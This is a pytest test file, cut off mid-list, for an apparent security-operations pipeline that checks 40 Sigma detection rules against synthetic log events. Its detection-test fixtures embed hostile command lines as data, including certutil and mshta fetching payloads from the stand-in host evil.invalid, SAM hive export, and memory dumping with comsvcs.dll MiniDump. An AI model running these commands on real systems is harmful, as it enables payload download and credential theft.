"""
AutoSOC Day 42 Verification & Calibration Closeout Suite — Week 6 Formal Sign-Off Matrix

Covers Pranjal's Day 42 security-pipeline verification scope strictly within Week 6:
  1. Formal 40-rule Sigma catalog closeout (UUIDs, hashes, sizes, max 64, pagination, sanitization).
  2. Complete rule-by-rule 40-rule matrix across Groups 1–5 (`1001`..`5009`):
       - Positive fixture
       - Case/value variation positive fixture
       - Negative benign fixture
       - Boundary / missing / null field fixture
       - Incorrect field types & unsupported unmapped telemetry fixture (zero accidental matches/errors)
  3. 32-event multi-source synthetic benign corporate replay reproduction (`1,280` rule evaluations, 0 FPs).
  4. Feature extraction (6 canonical namespaces), source-mapping parity, strict failure guards, & sync/async parity.
  5. HTTP & Kafka ingestion full pipeline verification (default disabled, temporary scoped opt-in, idempotency, failover).
  6. Read-only Week 7 interface-readiness assessment on `DetectionResult` / `DetectionResultRecord` without implementing Week 7 features.
"""

import asyncio
import copy
import hashlib
import inspect
import json
import math
from datetime import datetime, timedelta, timezone
from pathlib import Path
import re
import sys
from typing import Any, Dict, List, Tuple
from uuid import uuid4

from fastapi.testclient import TestClient
import pytest
import yaml

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from main import create_app  # noqa: E402
from app.core.config import Settings  # noqa: E402
from app.db.session import get_db  # noqa: E402
from app.detection.contracts import (  # noqa: E402
    MAX_RULE_ID_LENGTH,
    SigmaRuleCatalogQueryParams,
    _DETECTOR_ID_PATTERN,
    _RULE_ID_PATTERN,
)
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    to_detection_result_dto,
)
from app.detection.results_repository import validate_detection_result_record_payloads  # noqa: E402
from app.detection.sigma_catalog import SigmaCatalogService  # noqa: E402
from app.detection.sigma_config import (  # noqa: E402
    DEFAULT_RULES_DIR,
    DEFAULT_SIGMA_MAX_RULES,
    DEFAULT_TRUSTED_ROOT,
    SigmaConfig,
)
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_factory import (  # noqa: E402
    SigmaStrictLoadError,
    create_sigma_engine_bundle,
    resolve_safe_runtime_detection_hook,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    AUTOSOC_SIGMA_FIELD_MAP,
    MAX_SIGMA_YAML_BYTES,
    SigmaUnsupportedRuleError,
    load_sigma_rules_from_directory,
    parse_sigma_rule_yaml,
)
from app.events.features import (  # noqa: E402
    DeterministicFeatureExtractor,
    FeatureExtractionError,
)
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge, kafka_ingestion_bridge  # noqa: E402
from app.events.kafka_contract import (  # noqa: E402
    KafkaCorrelationMetadata,
    KafkaTopic,
    RawKafkaMessageContract,
    build_kafka_message_key,
)
from app.events.models import NormalizedEvent  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.schemas import IngestionEnvelope  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day36_detection_results_foundation import InMemoryDetectionResultsSession  # noqa: E402
from tests.test_day39_sigma_exec_lolbin_rules import _T1059_CASES, _T1218_CASES  # noqa: E402
from tests.test_day40_sigma_batch2_rules import _DAY40_CALIBRATION_CASES  # noqa: E402
from tests.test_day41_sigma_network_dns_cross_fp import (  # noqa: E402
    _auth_syslog,
    _build_batch3_calibration_matrix,
    _normalize,
    _suricata_json,
    _sysmon_process_create_xml,
    _sysmon_xml,
    _winsec_xml,
    _zeek_json,
    _zeek_tsv,
)

_NORMALIZER = DeterministicEventNormalizer()
_EXTRACTOR = DeterministicFeatureExtractor()
_RFC4122_UUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$"
)

_EXPECTED_40_RULE_IDS = frozenset(
    {
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(1001, 1006)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(2001, 2005)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(3001, 3013)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(4001, 4011)),
        *(f"6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d{i}" for i in range(5001, 5010)),
    }
)


def _wrong_type_corrupt_event(pos_ev: Dict[str, Any]) -> Tuple[Dict[str, Any], Dict[str, Any]]:
    """
    Build a copy of a normalized event and precomputed features injecting wrong Python types
    and unmapped telemetry keys while keeping event eligibility intact to verify type safety.
    """
    ev = copy.deepcopy(pos_ev)
    feats = _EXTRACTOR.extract_features(ev)

    ev["command_line"] = ["not", "a", "string"]
    ev["process"] = {"unexpected": "dict"}
    ev["domain"] = 98765
    ev["user"] = 404
    ev["destination_port"] = "not-an-int"

    meta = ev.setdefault("metadata", {})
    meta["process_path"] = {"bad": "path"}
    meta["parent_process"] = ["not-str"]
    sf = meta.setdefault("source_fields", {})
    if isinstance(sf, dict):
        # Preserve only structural service discriminators (log_type/EventID/program); corrupt leaf values
        for k in list(sf.keys()):
            if k in ("log_type", "EventID", "program", "auth_format"):
                continue
            sf[k] = {"corrupted_type": True, "nested": [1, None]}
        # Inject unmapped Day 41/Sysmon-8/telemetry fields to verify zero accidental hits
        sf["StartAddress"] = "0x7ffa00112233"
        sf["StartModule"] = "inject.dll"
        sf["StartFunction"] = "LoadLibraryW"
        sf["conn_state"] = "SF"
        sf["note"] = "Scan::Port_Scan"

    feats["dns"] = {
        "domain_length": "not-an-int",
        "subdomain_count": {"bad": 1},
        "tld": 123,
        "domain_entropy": "not-a-float",
    }
    feats["network"] = {
        "src_ip_private": "false",
        "dst_ip_private": "false",
        "dst_port_well_known": "true",
        "dst_port_suspicious": 1,
        "geo_country_src": 12,
        "geo_country_dst": ["US"],
        "is_external_to_internal": "true",
    }
    feats["process"] = {
        "process_name": 42,
        "has_encoded_command": "true",
        "command_line_length": "long",
        "parent_child_suspicious": "true",
        "is_lolbin": 1,
    }
    feats["file"] = {
        "has_hash": "true",
        "hash_known_malware": "true",
        "file_extension": [".exe"],
    }
    return ev, feats


def _build_all_40_rule_matrix() -> List[
    Tuple[str, str, str, Dict[str, Any], Dict[str, Any], Dict[str, Any], Dict[str, Any]]
]:
    """
    Build one unified `(group, rule_id, expected_tech, pos_ev, variant_pos_ev, neg_ev, boundary_missing_ev)`
    entry for every single one of the 40 integrated curated Sigma rules.
    """
    matrix: List[
        Tuple[str, str, str, Dict[str, Any], Dict[str, Any], Dict[str, Any], Dict[str, Any]]
    ] = [
        # Group 1 — Day 36 Baseline (1001..1005)
        (
            "group1_baseline",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001",
            "T1059.001",
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Program Files\PowerShell\7\PWSH.EXE", "PWSH.EXE -ENC aQBlAHgAIABgACgAaQByAG0AYAApAA==")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -NoProfile -Command Get-Date")),
            _normalize("sysmon", _sysmon_xml(1, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"})),
        ),
        (
            "group1_baseline",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002",
            "T1218",
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\certutil.exe", "certutil.exe -urlcache -split -f http://evil.invalid/a.exe")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\MSHTA.EXE", "MSHTA.EXE HTTPS://evil.invalid/payload.hta")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\certutil.exe", "certutil.exe -verifyctl -f C:\\Program Files\\corp.cer")),
            _normalize("sysmon", _sysmon_xml(1, {"Image": r"C:\Windows\System32\mshta.exe"})),
        ),
        (
            "group1_baseline",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003",
            "T1055",
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", parent_image=r"C:\Program Files\Microsoft Office\WINWORD.EXE")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\POWERSHELL.EXE", "powershell.exe -Command ls", parent_image=r"C:\Windows\System32\inetsrv\w3wp.exe")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\cmd.exe", "cmd.exe /c dir", parent_image=r"C:\Windows\explorer.exe")),
            _normalize("sysmon", _sysmon_xml(1, {"Image": r"C:\Windows\System32\cmd.exe"})),
        ),
        (
            "group1_baseline",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004",
            "T1071.004",
            _normalize("zeek", _zeek_json("dns", {"uid": "D42_1004A", "query": "a9f8c7b6d5e4f3a291827364.sub1.tunnel.example", "qtype_name": "A"})),
            _normalize("zeek", _zeek_tsv("dns", ["ts", "uid", "query", "qtype_name"], ["1796484900.0", "D42_1004B", "A1B2C3D4.E5F6.G7H8.I9J0.K1L2M3N4O5P6Q7R8.EXFIL.EXAMPLE", "A"])),
            _normalize("zeek", _zeek_json("dns", {"uid": "D42_1004N", "query": "outlook.office365.com", "qtype_name": "A"})),
            _normalize("zeek", _zeek_json("dns", {"uid": "D42_1004M"})),
        ),
        (
            "group1_baseline",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1005",
            "T1003",
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\reg.exe", r"reg.exe save hklm\sam C:\Temp\sam.hiv")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\RUNDLL32.EXE", r"RUNDLL32.EXE C:\Windows\System32\comsvcs.dll, MiniDump 612 C:\Temp\l.dmp full")),
            _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\reg.exe", r"reg.exe query HKLM\Software\Microsoft\Windows")),
            _normalize("sysmon", _sysmon_xml(1, {"Image": r"C:\Windows\System32\reg.exe"})),
        ),
        # Group 2 — Day 37 Source-Specific Baseline (2001..2004)
        (
            "group2_sources",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2001",
            "T1003.001",
            _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Tools\procdump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"})),
            _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"c:\users\public\dump.exe", "TargetImage": r"C:\WINDOWS\SYSTEM32\LSASS.EXE", "GrantedAccess": "0X1F3FFF"})),
            _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Windows\System32\svchost.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"})),
            _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Tools\procdump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe"})),
        ),
        (
            "group2_sources",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2002",
            "T1547.001",
            _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist", "Details": "powershell.exe -WindowStyle Hidden"})),
            _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKLM\SOFTWARE\MICROSOFT\WINDOWS\CURRENTVERSION\RUNONCE\Update", "Details": r"C:\ProgramData\agent.exe"})),
            _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive", "Details": r'"C:\Program Files\OneDrive\OneDrive.exe"'})),
            _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Empty"})),
        ),
        (
            "group2_sources",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003",
            "T1071.001",
            _normalize("zeek", _zeek_json("http", {"uid": "D42_2003A", "method": "GET", "host": "evil.invalid", "uri": "/payload.ps1", "user_agent": "Mozilla/5.0"})),
            _normalize("zeek", _zeek_tsv("http", ["ts", "uid", "method", "host", "uri", "user_agent"], ["1796484900.0", "D42_2003B", "post", "cdn.evil.invalid", "/api/v1/status", "sqlmap/1.8"])),
            _normalize("zeek", _zeek_json("http", {"uid": "D42_2003N", "method": "GET", "host": "intranet.corp.example", "uri": "/index.html", "user_agent": "Mozilla/5.0"})),
            _normalize("zeek", _zeek_json("http", {"uid": "D42_2003M", "method": "GET"})),
        ),
        (
            "group2_sources",
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004",
            "T1548.003",
            _normalize("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i", prog="sudo")),
            _normalize("auth", _auth_syslog("bob : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/visudo -c", prog="sudo")),
            _normalize("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl status nginx", prog="sudo")),
            _normalize("auth", _auth_syslog("alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/ls", prog="sudo")),
        ),
    ]

    # Group 3 — Day 39 Execution & LOLBIN Batch 1 (3001..3012)
    for rule_id, tech, pos_list, neg_list in (*_T1059_CASES, *_T1218_CASES):
        img0, cmd0 = pos_list[0]
        img1, cmd1 = pos_list[-1]
        neg_img, neg_cmd = neg_list[0]
        matrix.append(
            (
                "group3_day39_batch1",
                rule_id,
                tech,
                _normalize("sysmon", _sysmon_process_create_xml(img0, cmd0)),
                _normalize("sysmon", _sysmon_process_create_xml(img1.upper(), cmd1)),
                _normalize("sysmon", _sysmon_process_create_xml(neg_img, neg_cmd)),
                _normalize("sysmon", _sysmon_xml(1, {"Image": img0})),
            )
        )

    # Group 4 — Day 40 Injection, Credentials & Persistence Batch 2 (4001..4010)
    for rule_id, tech, pos_list, neg_list in _DAY40_CALIBRATION_CASES:
        eid0, data0 = pos_list[0]
        eid1, data1 = pos_list[-1]
        var_data1 = {k: (v.upper() if k == "Image" else v) for k, v in data1.items()}
        neid, ndata = neg_list[0]
        beid, bdata = neg_list[-1] if len(neg_list) > 1 else (eid0, {})
        matrix.append(
            (
                "group4_day40_batch2",
                rule_id,
                tech,
                _normalize("sysmon", _sysmon_xml(eid0, data0)),
                _normalize("sysmon", _sysmon_xml(eid1, var_data1)),
                _normalize("sysmon", _sysmon_xml(neid, ndata)),
                _normalize("sysmon", _sysmon_xml(beid, bdata)),
            )
        )

    # Group 5 — Day 41 Network, DNS, Suricata & Auth Batch 3 (5001..5009)
    from tests.test_day41_sigma_network_dns_cross_fp import _DAY41_BATCH3_META

    for rule_id, pos_list, neg_list in _build_batch3_calibration_matrix():
        src0, pay0 = pos_list[0]
        src1, pay1 = pos_list[-1]
        nsrc, npay = neg_list[0]
        msrc, mpay = neg_list[-1]
        matrix.append(
            (
                "group5_day41_batch3",
                rule_id,
                _DAY41_BATCH3_META[rule_id][0],
                _normalize(src0, pay0),
                _normalize(src1, pay1),
                _normalize(nsrc, npay, allow_warnings=True),
                _normalize(msrc, mpay, allow_warnings=True),
            )
        )

    return matrix


def test_day42_formal_40_rule_catalog_closeout_metadata_hashes_and_pagination(
    tmp_path: Path,
) -> None:
    report = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
    )
    assert report.issues == ()
    assert report.loaded_count == 40
    assert report.loaded_count <= DEFAULT_SIGMA_MAX_RULES == 64
    assert len(set(report.rule_ids)) == 40
    assert set(report.rule_ids) == _EXPECTED_40_RULE_IDS

    # Deterministic repeat hashing across repeated loads
    report2 = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR,
        trusted_root=DEFAULT_TRUSTED_ROOT,
    )
    assert [r.metadata.rule_hash for r in report.rules] == [
        r.metadata.rule_hash for r in report2.rules
    ]

    strict_bundle = create_sigma_engine_bundle(
        Settings(_env_file=None, SIGMA_DETECTION_ENABLED=True, SIGMA_FAIL_ON_INVALID_RULES=True)
    )
    assert strict_bundle.enabled is True
    assert strict_bundle.loaded_rule_count == 40
    assert strict_bundle.issue_count == 0

    for loaded in report.rules:
        meta = loaded.metadata
        assert _RFC4122_UUID_RE.fullmatch(meta.rule_id)
        assert len(meta.rule_id) <= MAX_RULE_ID_LENGTH
        assert _RULE_ID_PATTERN.fullmatch(meta.rule_id)
        assert _DETECTOR_ID_PATTERN.fullmatch(meta.rule_id)
        assert meta.status == "experimental"
        assert 1 <= meta.severity <= 5
        assert meta.rule_hash.startswith("sha256:")
        assert meta.mitre_techniques and meta.mitre_tactics
        assert meta.source_path is not None

        raw_bytes = (DEFAULT_RULES_DIR / meta.source_path).read_bytes()
        assert len(raw_bytes) <= MAX_SIGMA_YAML_BYTES
        parsed_yaml = yaml.safe_load(raw_bytes.decode("utf-8"))
        assert isinstance(parsed_yaml, dict) and parsed_yaml.get("falsepositives")

    # Sanitized catalog pagination and status with 40 rules (20 on page 1, 20 on page 2)
    catalog_svc = SigmaCatalogService(settings_obj=Settings(_env_file=None))
    st = catalog_svc.get_status()
    assert st.status.value == "disabled"
    assert st.runtime_enabled is False
    assert st.loaded_rules_count == 40
    assert st.invalid_rules_count == 0
    assert st.http_ingestion_hook_active is False
    assert st.kafka_ingestion_hook_active is False

    page1 = catalog_svc.list_rules(SigmaRuleCatalogQueryParams(limit=20, offset=0))
    page2 = catalog_svc.list_rules(SigmaRuleCatalogQueryParams(limit=20, offset=20))
    assert page1.total == 40 and page1.count == 20 and page1.has_more is True
    assert page2.total == 40 and page2.count == 20 and page2.has_more is False
    paged_ids = {i.rule_id for i in page1.items} | {i.rule_id for i in page2.items}
    assert paged_ids == _EXPECTED_40_RULE_IDS

    serialized = json.dumps(page1.model_dump()) + json.dumps(page2.model_dump())
    assert str(DEFAULT_RULES_DIR) not in serialized
    assert "rules_sigma" not in serialized
    assert all("source_path" not in item.model_dump() for item in page1.items + page2.items)

    # Strict size / duplicate limits still reject invalid directories cleanly
    dup_dir = tmp_path / "dup42"
    dup_dir.mkdir()
    sample = (DEFAULT_RULES_DIR / "win_powershell_encoded_command.yml").read_text(encoding="utf-8")
    (dup_dir / "dup_a.yml").write_text(sample, encoding="utf-8")
    (dup_dir / "dup_b.yml").write_text(sample, encoding="utf-8")
    with pytest.raises(SigmaStrictLoadError):
        create_sigma_engine_bundle(
            config=SigmaConfig(
                enabled=True,
                trusted_root=tmp_path,
                rules_dir=dup_dir,
                fail_on_invalid_rules=True,
            )
        )


@pytest.mark.parametrize(
    "group_name,rule_id,expected_tech,pos_ev,var_pos_ev,neg_ev,boundary_ev",
    _build_all_40_rule_matrix(),
    ids=[f"{c[0]}_{c[1][-4:]}" for c in _build_all_40_rule_matrix()],
)
def test_day42_rule_by_rule_40_rule_calibration_matrix(
    group_name: str,
    rule_id: str,
    expected_tech: str,
    pos_ev: Dict[str, Any],
    var_pos_ev: Dict[str, Any],
    neg_ev: Dict[str, Any],
    boundary_ev: Dict[str, Any],
) -> None:
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    # 1. Positive & case/value variation fixtures
    for variant_label, ev in (("positive", pos_ev), ("variation", var_pos_ev)):
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rules_executed == 40
        assert out.rule_errors == []
        matched = [r for r in out.results if r.detector_id == rule_id]
        assert len(matched) == 1, f"{group_name}/{rule_id} failed {variant_label}"
        assert expected_tech in matched[0].mitre_techniques
        assert matched[0].confidence == 1.0

    # 2. Negative & boundary/missing/null fixtures
    for neg_label, ev in (("negative", neg_ev), ("boundary_missing", boundary_ev)):
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        assert not any(
            r.detector_id == rule_id for r in out.results
        ), f"{group_name}/{rule_id} unexpected hit on {neg_label}"

    # 3. Incorrect field types & unsupported unmapped telemetry fields
    bad_ev, bad_feats = _wrong_type_corrupt_event(pos_ev)
    bad_out = engine.evaluate_event_outcome(bad_ev, features=bad_feats)
    assert bad_out.eligible is True
    assert bad_out.rule_errors == []
    assert not any(
        r.detector_id == rule_id for r in bad_out.results
    ), f"{group_name}/{rule_id} matched corrupted wrong-type fixture"


def test_day42_multi_source_benign_corporate_replay_reproduction() -> None:
    """Reproduce the 32-fixture multi-source benign replay across all 40 rules (1,280 evaluations)."""
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    corporate_corpus = [
        _normalize("sysmon", _sysmon_process_create_xml(r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\alice\Documents\Q4.docx"', parent_image=r"C:\Windows\explorer.exe")),
        _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -NoProfile -Command Get-Service wuauserv", parent_image=r"C:\Windows\System32\WindowsTerminal.exe")),
        _normalize("sysmon", _sysmon_xml(3, {"Image": r"C:\Program Files\Google\Chrome\Application\chrome.exe", "SourceIp": "10.10.1.25", "SourcePort": "54010", "DestinationIp": "198.51.100.12", "DestinationPort": "443", "Protocol": "tcp"})),
        _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Windows\System32\svchost.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1000"})),
        _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "Image": r"C:\Program Files\Microsoft OneDrive\OneDriveSetup.exe", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive", "Details": r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background'})),
        _normalize("zeek", _zeek_json("conn", {"uid": "D42ZC1", "id.orig_h": "10.10.1.25", "id.orig_p": 54011, "id.resp_h": "198.51.100.12", "id.resp_p": 443, "proto": "tcp", "conn_state": "SF"})),
        _normalize("zeek", _zeek_json("conn", {"uid": "D42ZC2", "id.orig_h": "10.10.1.25", "id.orig_p": 54012, "id.resp_h": "10.10.0.15", "id.resp_p": 445, "proto": "tcp", "conn_state": "SF"})),
        _normalize("zeek", _zeek_json("dns", {"uid": "D42ZD1", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.2", "id.resp_p": 53, "proto": "udp", "query": "outlook.office365.com", "qtype_name": "A", "rcode_name": "NOERROR"})),
        _normalize("zeek", _zeek_json("dns", {"uid": "D42ZD2", "id.orig_h": "10.10.0.25", "id.resp_h": "8.8.8.8", "id.resp_p": 53, "proto": "udp", "query": "_dmarc.mail.corp.example", "qtype_name": "TXT", "rcode_name": "NOERROR"})),
        _normalize("zeek", _zeek_json("dns", {"uid": "D42ZD3", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.2", "id.resp_p": 53, "proto": "udp", "query": "100.1.10.10.in-addr.arpa", "qtype_name": "PTR", "rcode_name": "NOERROR"})),
        _normalize("zeek", _zeek_json("dns", {"uid": "D42ZD4", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.2", "id.resp_p": 53, "proto": "udp", "query": "missing-finance-report.com", "qtype_name": "A", "rcode_name": "NXDOMAIN"})),
        _normalize("zeek", _zeek_json("http", {"uid": "D42ZH1", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.30", "id.resp_p": 443, "method": "GET", "host": "intranet.corp.example", "uri": "/api/v1/announcements", "user_agent": "Mozilla/5.0", "status_code": 200})),
        _normalize("zeek", _zeek_json("ssl", {"uid": "D42ZS1", "id.orig_h": "10.10.1.25", "id.resp_h": "198.51.100.12", "id.resp_p": 443, "version": "TLSv13", "cipher": "TLS_AES_128_GCM_SHA256", "server_name": "login.microsoftonline.com", "resumed": True, "established": True, "validation_status": "ok"})),
        _normalize("zeek", _zeek_json("ssl", {"uid": "D42ZS2", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.40", "id.resp_p": 8443, "version": "TLSv12", "cipher": "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256", "established": True, "validation_status": "self signed certificate"})),
        _normalize("zeek", _zeek_json("files", {"fuid": "D42ZF1", "source": "HTTP", "mime_type": "application/pdf", "filename": "Q4-Security-Brief.pdf", "total_bytes": 184320})),
        _normalize("zeek", _zeek_json("files", {"fuid": "D42ZF2", "source": "HTTP", "mime_type": "application/x-msi", "filename": "agent-upgrade.msi", "total_bytes": 5242880})),
        _normalize("zeek", _zeek_json("notice", {"uid": "D42ZN1", "note": "CaptureLoss::Too_Much_Loss", "severity": "notice", "msg": "Capture rate dropped 0.1%"})),
        _normalize("zeek", _zeek_json("weird", {"uid": "D42ZW1", "name": "above_hole_data_without_any_acks", "notice": False})),
        _normalize("suricata", _suricata_json({"event_type": "flow", "flow_id": 4201, "src_ip": "10.10.1.25", "src_port": 54100, "dest_ip": "198.51.100.12", "dest_port": 443, "proto": "TCP"})),
        _normalize("suricata", _suricata_json({"event_type": "dns", "flow_id": 4202, "src_ip": "10.10.1.25", "dest_ip": "10.10.0.2", "dest_port": 53, "proto": "UDP", "dns": {"rrname": "api.github.com", "rrtype": "A"}})),
        _normalize("suricata", _suricata_json({"event_type": "http", "flow_id": 4203, "src_ip": "10.10.1.25", "dest_ip": "10.10.0.30", "dest_port": 80, "proto": "TCP", "http": {"hostname": "intranet.corp.example", "url": "/health", "http_method": "GET", "status": 200}})),
        _normalize("suricata", _suricata_json({"event_type": "tls", "flow_id": 4204, "src_ip": "10.10.1.25", "dest_ip": "198.51.100.12", "dest_port": 443, "proto": "TCP", "tls": {"sni": "docs.python.org"}})),
        _normalize("suricata", _suricata_json({"event_type": "alert", "flow_id": 4205, "src_ip": "10.10.1.25", "dest_ip": "198.51.100.12", "dest_port": 443, "proto": "TCP", "alert": {"severity": 3, "action": "allowed", "signature_id": 2000010, "signature": "ET INFO Observed External TLS Traffic", "category": "Not Suspicious Traffic"}})),
        _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "alice", "TargetDomainName": "CORP", "LogonType": "2", "IpAddress": "127.0.0.1"}, computer="CORP-LT-042")),
        _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "alice", "TargetDomainName": "CORP", "LogonType": "3", "IpAddress": "10.10.1.25"}, computer="FS01.corp.local")),
        _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "bob", "TargetDomainName": "CORP", "LogonType": "10", "IpAddress": "10.10.1.50"}, computer="JUMP01.corp.local")),
        _normalize("windows_event_log", _winsec_xml(4625, {"TargetUserName": "alice", "LogonType": "3", "Status": "0xc000006d", "SubStatus": "0xc000006a", "IpAddress": "10.10.1.25", "WorkstationName": "CORP-LT-042"})),
        _normalize("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "WKST042$", "TargetUserName": "svc_patch", "TargetServerName": "wsus.corp.local", "ProcessName": r"C:\Windows\System32\winlogon.exe", "IpAddress": "10.10.1.25"})),
        _normalize("auth", _auth_syslog("Accepted publickey for alice from 10.10.1.25 port 55200 ssh2")),
        _normalize("auth", _auth_syslog("Failed password for alice from 10.10.1.25 port 55201 ssh2")),
        _normalize("auth", _auth_syslog("Disconnected from user alice 10.10.1.25 port 55200")),
        _normalize("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl status nginx", prog="sudo")),
    ]
    assert len(corporate_corpus) == 32

    total_rule_evals = 0
    unexpected: List[str] = []
    for ev in corporate_corpus:
        snapshot = copy.deepcopy(ev)
        out = engine.evaluate_event_outcome(ev)
        assert ev == snapshot
        assert out.eligible is True
        assert out.rules_executed == 40
        assert out.rule_errors == []
        total_rule_evals += out.rules_executed
        for res in out.results:
            unexpected.append(res.detector_id)

    assert total_rule_evals == 1280
    assert unexpected == []


def test_day42_feature_extraction_six_namespaces_mappings_and_parity() -> None:
    extractor = DeterministicFeatureExtractor()
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    multi_source_events = [
        _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=")),
        _normalize("zeek", _zeek_json("dns", {"uid": "F42_DNS", "id.orig_h": "10.0.1.10", "id.resp_h": "8.8.8.8", "id.resp_p": 53, "query": "84f1c9a2e4b8d103.c2.tunnel", "qtype_name": "NULL"})),
        _normalize("suricata", _suricata_json({"event_type": "alert", "flow_id": 4299, "src_ip": "198.51.100.77", "dest_ip": "10.0.1.10", "dest_port": 4444, "proto": "TCP", "alert": {"severity": 1, "action": "allowed", "signature": "ET MALWARE Beacon", "category": "A Network Trojan was Detected"}})),
        _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "Administrator", "LogonType": "10", "IpAddress": "203.0.113.20"})),
